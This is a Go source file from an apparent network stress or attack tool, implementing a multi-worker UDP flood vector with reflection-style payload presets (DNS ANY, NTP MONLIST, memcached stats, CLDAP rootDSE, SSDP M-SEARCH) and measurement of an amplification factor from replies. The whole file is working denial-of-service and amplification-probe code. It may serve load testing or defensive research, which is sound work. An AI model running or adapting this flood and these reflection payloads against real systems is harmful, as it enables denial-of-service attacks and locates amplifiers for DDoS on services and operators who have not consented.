package attack

import (
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"math/rand/v2"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/giuskywalkerxyz/squall/internal/engine"
)

const (
	// udpDefaultRawSize is the raw preset's datagram length when
	// Config.PayloadSize is unset (<= 0).
	udpDefaultRawSize = 512
	// udpMaxPayload is the largest UDP payload over IPv4 (65535 - 20 - 8).
	udpMaxPayload = 65507
	// udpReplyPoll is how often a reply reader wakes up to check ctx.
	udpReplyPoll = 200 * time.Millisecond
)

// UDPPresetNames returns the udp payload presets in canonical order.
func UDPPresetNames() []string {
	return []string{"raw", "dns", "ntp", "memcached", "cldap", "ssdp"}
}

// NormalizeUDPPreset lower-cases and validates a preset name. An empty name
// means "raw". Unknown names return an error listing the valid presets.
func NormalizeUDPPreset(p string) (string, error) {
	n := strings.ToLower(strings.TrimSpace(p))
	if n == "" {
		return "raw", nil
	}
	for _, v := range UDPPresetNames() {
		if n == v {
			return n, nil
		}
	}
	return "", fmt.Errorf("unknown udp preset %q (valid presets: %s)", p, strings.Join(UDPPresetNames(), ", "))
}

// BuildUDPPayload returns the datagram for the named preset.
//
//   - raw: PayloadSize random bytes (default 512 when <= 0, clamped to 1..65507).
//   - dns: a recursive query (RD=1, QTYPE=ANY, QCLASS=IN) for a random label
//     under example.com.
//   - ntp: a 48-byte NTP mode-7 MONLIST request.
//   - memcached: "stats\r\n", the UDP stats request.
//   - cldap: a BER-encoded LDAP rootDSE searchRequest.
//   - ssdp: an SSDP M-SEARCH for ssdp:all.
//
// r supplies randomness (nil falls back to the global generator). Every call
// returns a fresh slice owned by the caller.
func BuildUDPPayload(preset string, payloadSize int, r *rand.Rand) ([]byte, error) {
	p, err := NormalizeUDPPreset(preset)
	if err != nil {
		return nil, err
	}
	switch p {
	case "raw":
		n := payloadSize
		if n <= 0 {
			n = udpDefaultRawSize
		}
		if n > udpMaxPayload {
			n = udpMaxPayload
		}
		b := make([]byte, n)
		fillRandom(r, b)
		return b, nil
	case "dns":
		return DNSQueryPayload(randomDNSName(r), randomUint16(r)), nil
	case "ntp":
		return NTPMonlistPayload(), nil
	case "memcached":
		return MemcachedStatsPayload(), nil
	case "cldap":
		return CLDAPRootDSEPayload(), nil
	case "ssdp":
		return SSDPMSearchPayload(), nil
	}
	return nil, fmt.Errorf("unknown udp preset %q", preset)
}

// fillRandom fills b with random bytes, eight at a time.
func fillRandom(r *rand.Rand, b []byte) {
	next := rand.Uint64
	if r != nil {
		next = r.Uint64
	}
	i := 0
	for ; i+8 <= len(b); i += 8 {
		binary.LittleEndian.PutUint64(b[i:i+8], next())
	}
	if i < len(b) {
		v := next()
		for ; i < len(b); i++ {
			b[i] = byte(v)
			v >>= 8
		}
	}
}

func randomUint16(r *rand.Rand) uint16 {
	if r != nil {
		return uint16(r.Uint32())
	}
	return uint16(rand.Uint32())
}

// randomDNSName returns a 12-character lower-case alphanumeric label under
// the fixed example domain example.com. The label is random per query so
// resolvers cannot answer from a shared cache, while the domain stays inside
// a reserved documentation zone (RFC 2606).
func randomDNSName(r *rand.Rand) string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
	const labelLen = 12
	var b [labelLen]byte
	for i := range b {
		if r != nil {
			b[i] = alphabet[r.IntN(len(alphabet))]
		} else {
			b[i] = alphabet[rand.IntN(len(alphabet))]
		}
	}
	return string(b[:]) + ".example.com"
}

// DNSQueryPayload encodes a standard DNS query message for qname: header
// (ID, flags 0x0100 = RD, QDCOUNT 1), the QNAME as length-prefixed labels
// terminated by the root label, then QTYPE 255 (ANY) and QCLASS 1 (IN).
// ANY is used because a reflection responder answers it with everything it
// caches for the name.
func DNSQueryPayload(qname string, id uint16) []byte {
	msg := make([]byte, 12, 12+len(qname)+6)
	binary.BigEndian.PutUint16(msg[0:2], id)
	binary.BigEndian.PutUint16(msg[2:4], 0x0100) // QR=0 OPCODE=0 AA=0 TC=0 RD=1
	binary.BigEndian.PutUint16(msg[4:6], 1)      // QDCOUNT
	// ANCOUNT, NSCOUNT and ARCOUNT stay zero.
	for _, label := range strings.Split(strings.TrimSuffix(qname, "."), ".") {
		if label == "" {
			continue
		}
		if len(label) > 63 {
			label = label[:63]
		}
		msg = append(msg, byte(len(label)))
		msg = append(msg, label...)
	}
	msg = append(msg, 0)                          // root label
	msg = binary.BigEndian.AppendUint16(msg, 255) // QTYPE = ANY
	msg = binary.BigEndian.AppendUint16(msg, 1)   // QCLASS = IN
	return msg
}

// NTPMonlistPayload returns the 48-byte NTP mode-7 MONLIST request used to
// solicit the (up to 600-entry) peer list from older ntpd servers: request
// code 42 (0x2a) with the sequence number 3, i.e. bytes 0x17 0x00 0x03 0x2a
// followed by 44 zero bytes.
func NTPMonlistPayload() []byte {
	p := make([]byte, 48)
	p[0], p[1], p[2], p[3] = 0x17, 0x00, 0x03, 0x2a
	return p
}

// MemcachedStatsPayload returns the UDP stats request "stats\r\n".
func MemcachedStatsPayload() []byte {
	return []byte("stats\r\n")
}

// CLDAPRootDSEPayload returns a BER-encoded LDAPv3 SearchRequest for the
// rootDSE, the datagram used for CLDAP reflection. Byte layout (28 bytes):
//
//	30 1a                         LDAPMessage SEQUENCE, length 26
//	  02 01 01                    messageID INTEGER 1
//	  63 15                       SearchRequest [APPLICATION 3], length 21
//	    04 00                     baseObject "" (rootDSE)
//	    0a 01 00                  scope baseObject (0)
//	    0a 01 00                  derefAliases never (0)
//	    02 01 00                  sizeLimit 0
//	    02 01 00                  timeLimit 0
//	    01 01 00                  typesOnly FALSE
//	    87 00                     filter present ""
//	    30 00                     attributes SEQUENCE OF (empty = all user attrs)
func CLDAPRootDSEPayload() []byte {
	return []byte{
		0x30, 0x1a,
		0x02, 0x01, 0x01,
		0x63, 0x15,
		0x04, 0x00,
		0x0a, 0x01, 0x00,
		0x0a, 0x01, 0x00,
		0x02, 0x01, 0x00,
		0x02, 0x01, 0x00,
		0x01, 0x01, 0x00,
		0x87, 0x00,
		0x30, 0x00,
	}
}

// SSDPMSearchPayload returns a UPnP SSDP M-SEARCH discovery datagram
// (ST ssdp:all, MX 1). It is addressed to the SSDP multicast group when sent
// to a UPnP responder; the udp vector simply sends it to the target.
func SSDPMSearchPayload() []byte {
	return []byte("M-SEARCH * HTTP/1.1\r\n" +
		"HOST: 239.255.255.250:1900\r\n" +
		"MAN: \"ssdp:discover\"\r\n" +
		"MX: 1\r\n" +
		"ST: ssdp:all\r\n\r\n")
}

// udpAttacker is the "udp" vector: a UDP datagram flood with optional
// reflection-style payloads. Every worker owns one unconnected UDP socket and
// a reader goroutine on that socket. The reader counts each reply as a
// response with its byte length, which feeds BytesRecv and lets the report
// show an amplification factor (bytes received / bytes sent). Replies on a
// closed port surface as transient errors and are counted, not fatal.
type udpAttacker struct{}

func init() { Register("udp", func() Attacker { return udpAttacker{} }) }

// Run implements Attacker.
func (udpAttacker) Run(ctx context.Context, cfg Config, col *engine.Collector, lim *engine.Limiter) error {
	preset, err := NormalizeUDPPreset(cfg.Preset)
	if err != nil {
		return err
	}
	dst, network, err := resolveUDPTarget(ctx, cfg.Target)
	if err != nil {
		return err
	}
	workers := effectiveWorkers(cfg)

	// Bind every socket before starting workers so a failure leaves nothing
	// running behind.
	conns := make([]*net.UDPConn, 0, workers)
	local := &net.UDPAddr{IP: net.IPv4zero}
	if network == "udp6" {
		local = &net.UDPAddr{IP: net.IPv6unspecified}
	}
	for i := 0; i < workers; i++ {
		conn, err := net.ListenUDP(network, local)
		if err != nil {
			for _, c := range conns {
				c.Close()
			}
			return fmt.Errorf("open socket: %w", err)
		}
		conns = append(conns, conn)
	}

	var wg sync.WaitGroup
	for _, conn := range conns {
		wg.Add(1)
		go func(conn *net.UDPConn) {
			defer wg.Done()
			var readers sync.WaitGroup
			readers.Add(1)
			go func() {
				defer readers.Done()
				udpReadLoop(ctx, conn, col)
			}()
			udpSendLoop(ctx, conn, dst, preset, cfg.PayloadSize, newRand(), col, lim)
			// Closing the socket unblocks the reader's pending ReadFromUDP.
			_ = conn.Close()
			readers.Wait()
		}(conn)
	}
	wg.Wait()
	return nil
}

// udpSendLoop is one worker's send path: limiter -> build payload -> send ->
// record. BuildUDPPayload cannot fail for a normalised preset.
func udpSendLoop(ctx context.Context, conn *net.UDPConn, dst *net.UDPAddr, preset string, payloadSize int, rng *rand.Rand, col *engine.Collector, lim *engine.Limiter) {
	for {
		if err := lim.Wait(ctx); err != nil {
			return
		}
		if ctx.Err() != nil {
			return
		}
		payload, err := BuildUDPPayload(preset, payloadSize, rng)
		if err != nil {
			col.AddError()
			return
		}
		n, err := conn.WriteToUDP(payload, dst)
		if err != nil {
			if ctx.Err() != nil {
				return
			}
			col.AddError()
			if !sleepCtx(ctx, time.Millisecond) {
				return
			}
			continue
		}
		col.AddSent(1, int64(n))
	}
}

// udpReadLoop counts replies arriving on one worker's socket. It polls with a
// short read deadline so it notices ctx cancellation even when no reply ever
// arrives. AddResponse(0, 0, n) already adds n to BytesRecv, so no separate
// AddBytesRecv call is needed.
func udpReadLoop(ctx context.Context, conn *net.UDPConn, col *engine.Collector) {
	buf := make([]byte, 65535)
	for {
		if ctx.Err() != nil {
			return
		}
		_ = conn.SetReadDeadline(time.Now().Add(udpReplyPoll))
		n, _, err := conn.ReadFromUDP(buf)
		if n > 0 {
			col.AddResponse(0, 0, int64(n))
		}
		if err != nil {
			if ctx.Err() != nil || errors.Is(err, net.ErrClosed) {
				return
			}
			if ne, ok := err.(net.Error); ok && ne.Timeout() {
				continue
			}
			// ICMP-driven errors such as ECONNREFUSED are transient for a
			// flood; keep reading.
			continue
		}
	}
}

// resolveUDPTarget parses host:port for the udp vector and picks the socket
// family from the destination. Hostnames are resolved with a preference for
// IPv4 so "localhost" reaches a 127.0.0.1 responder.
func resolveUDPTarget(ctx context.Context, target string) (*net.UDPAddr, string, error) {
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		return nil, "", fmt.Errorf("target %q must be host:port: %w", target, err)
	}
	port, err := net.LookupPort("udp", portStr)
	if err != nil || port < 1 || port > 65535 {
		return nil, "", fmt.Errorf("invalid port %q in target %q", portStr, target)
	}
	if host == "" {
		return nil, "", fmt.Errorf("target %q has no host", target)
	}
	if ip := net.ParseIP(host); ip != nil {
		if v4 := ip.To4(); v4 != nil {
			return &net.UDPAddr{IP: v4, Port: port}, "udp4", nil
		}
		return &net.UDPAddr{IP: ip, Port: port}, "udp6", nil
	}
	ips, err := net.DefaultResolver.LookupIPAddr(ctx, host)
	if err != nil {
		return nil, "", fmt.Errorf("resolve %q: %w", host, err)
	}
	var v6 net.IP
	for _, ip := range ips {
		if v4 := ip.IP.To4(); v4 != nil {
			return &net.UDPAddr{IP: v4, Port: port}, "udp4", nil
		}
		if v6 == nil {
			v6 = ip.IP
		}
	}
	if v6 != nil {
		return &net.UDPAddr{IP: v6, Port: port}, "udp6", nil
	}
	return nil, "", fmt.Errorf("resolve %q: no addresses", host)
}
